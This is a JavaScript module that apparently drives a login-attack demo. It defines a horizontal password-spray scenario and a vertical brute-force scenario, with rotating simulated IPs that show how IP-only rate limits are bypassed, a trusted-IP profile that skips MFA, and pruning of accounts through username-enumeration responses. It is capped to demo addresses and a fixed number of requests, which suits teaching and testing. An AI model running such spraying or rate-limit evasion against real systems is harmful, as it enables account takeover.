import {
  ALLOWED_SIMULATED_IPS,
  BETWEEN_REQUESTS_MS,
  MAX_ATTEMPTS_PER_RUN,
  SIMULATED_ROTATING_POOL,
  SIMULATED_SOURCE_IP,
  TRUSTED_HOME_IP,
} from "./config.js";
import { loadWordlists } from "./storage.js";

const wait = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

export const IP_PROFILES = Object.freeze({
  single: {
    id: "single",
    label: "Single simulated source (192.0.2.10)",
    description:
      "Sends all requests from one RFC 5737 address (triggers 8-req/60s rate limit on secured).",
  },
  rotating: {
    id: "rotating",
    label: "Rotating RFC 5737 pool (192.0.2.10–.18)",
    description:
      "Cycles through 9 reserved documentation IPs to show IP rotation bypassing IP-only rate limits.",
  },
  trusted: {
    id: "trusted",
    label: "Trusted home IP (192.168.1.10)",
    description:
      "Uses Alice's seeded known_ips address so Alice bypasses new-IP MFA while others still trigger MFA.",
  },
});

export function resolveSimulatedIp(ipProfile, index) {
  let candidate = SIMULATED_SOURCE_IP;
  if (ipProfile === "rotating") {
    candidate = SIMULATED_ROTATING_POOL[index % SIMULATED_ROTATING_POOL.length];
  } else if (ipProfile === "trusted") {
    candidate = TRUSTED_HOME_IP;
  }

  if (!ALLOWED_SIMULATED_IPS.has(candidate)) {
    throw new Error("Simulated IP outside allowed documentation/demo set.");
  }
  return candidate;
}

export const SCENARIOS = Object.freeze({
  horizontal: {
    id: "horizontal",
    name: "Horizontal password spray",
    description:
      "Sprays each saved password across all saved usernames/emails per round, filtering non-existent accounts on Round 1 when leaked and handling rate limits and MFA by default.",
    async execute(sendLoginAttempt, options = {}) {
      const { identifiers, passwords } = await loadWordlists();
      const ipProfile = options.ipProfile || "single";

      const outcomes = [];
      const prunedIdentifiers = new Set();
      const compromisedIdentifiers = new Set();
      let networkCount = 0;
      let sourceRateLimited = false;

      for (let roundIdx = 0; roundIdx < passwords.length; roundIdx += 1) {
        const password = passwords[roundIdx];
        const roundLabel = `Round ${roundIdx + 1} (${password})`;

        for (const identifier of identifiers) {
          if (
            prunedIdentifiers.has(identifier) ||
            compromisedIdentifiers.has(identifier)
          ) {
            continue;
          }

          if (networkCount >= MAX_ATTEMPTS_PER_RUN) {
            outcomes.push({
              username: identifier,
              simulatedIp: "—",
              phase: roundLabel,
              httpStatus: null,
              outcome: "Skipped (run cap reached)",
              message: `Stopped at hard limit of ${MAX_ATTEMPTS_PER_RUN} network requests per run.`,
              at: new Date().toISOString(),
            });
            continue;
          }

          if (sourceRateLimited && ipProfile !== "rotating") {
            outcomes.push({
              username: identifier,
              simulatedIp: resolveSimulatedIp(ipProfile, networkCount),
              phase: roundLabel,
              httpStatus: null,
              outcome: "Skipped (source rate-limited)",
              message: "Halted remaining probes from this IP after HTTP 429.",
              at: new Date().toISOString(),
            });
            continue;
          }

          const simulatedIp = resolveSimulatedIp(ipProfile, networkCount);
          const res = await sendLoginAttempt({
            username: identifier,
            password,
            simulatedIp,
            phase: roundLabel,
          });
          outcomes.push(res);
          networkCount += 1;

          if (res.httpStatus === 429 && ipProfile !== "rotating") {
            sourceRateLimited = true;
            continue;
          }

          // Round 1 enumeration filtering: prune accounts explicitly reported as missing
          if (
            roundIdx === 0 &&
            res.message.toLowerCase().includes("username not exist")
          ) {
            prunedIdentifiers.add(identifier);
          }

          // Stop spraying further rounds at accounts that already matched
          if (
            res.outcome === "Authentication accepted" ||
            res.outcome === "MFA challenge"
          ) {
            compromisedIdentifiers.add(identifier);
          }

          if (networkCount < MAX_ATTEMPTS_PER_RUN) {
            await wait(BETWEEN_REQUESTS_MS);
          }
        }
      }

      return outcomes;
    },
  },

  vertical: {
    id: "vertical",
    name: "Vertical brute-force attempt",
    description:
      "Tests up to 6 sequential attempts against the first saved username/email to compare target responses across branches.",
    async execute(sendLoginAttempt, options = {}) {
      const { identifiers, passwords } = await loadWordlists();
      const targetIdentifier = identifiers[0];
      const ipProfile = options.ipProfile || "single";
      const outcomes = [];
      let sourceRateLimited = false;

      const attemptPasswords = Array.from(
        { length: 6 },
        (_, idx) => passwords[idx % passwords.length],
      );

      for (let i = 0; i < attemptPasswords.length; i += 1) {
        const password = attemptPasswords[i];
        const simulatedIp = resolveSimulatedIp(ipProfile, i);
        const phaseLabel = `Attempt #${i + 1} (${password})`;

        if (sourceRateLimited && ipProfile !== "rotating") {
          outcomes.push({
            username: targetIdentifier,
            simulatedIp,
            phase: phaseLabel,
            httpStatus: null,
            outcome: "Skipped (source rate-limited)",
            message: "Halted remaining attempts from this IP after HTTP 429.",
            at: new Date().toISOString(),
          });
          continue;
        }

        const res = await sendLoginAttempt({
          username: targetIdentifier,
          password,
          simulatedIp,
          phase: phaseLabel,
        });
        outcomes.push(res);

        if (res.httpStatus === 429 && ipProfile !== "rotating") {
          sourceRateLimited = true;
        }

        if (i < attemptPasswords.length - 1) {
          await wait(BETWEEN_REQUESTS_MS);
        }
      }

      return outcomes;
    },
  },
});

export async function executeScenario(
  scenario,
  sendLoginAttempt,
  options = {},
) {
  const outcomes = await scenario.execute(sendLoginAttempt, options);
  const networkAttempts = outcomes.filter(
    (item) => item.httpStatus !== null || item.outcome.includes("Target"),
  );
  if (networkAttempts.length > MAX_ATTEMPTS_PER_RUN) {
    throw new Error("Scenario exceeded the permitted request bound.");
  }
  return outcomes;
}
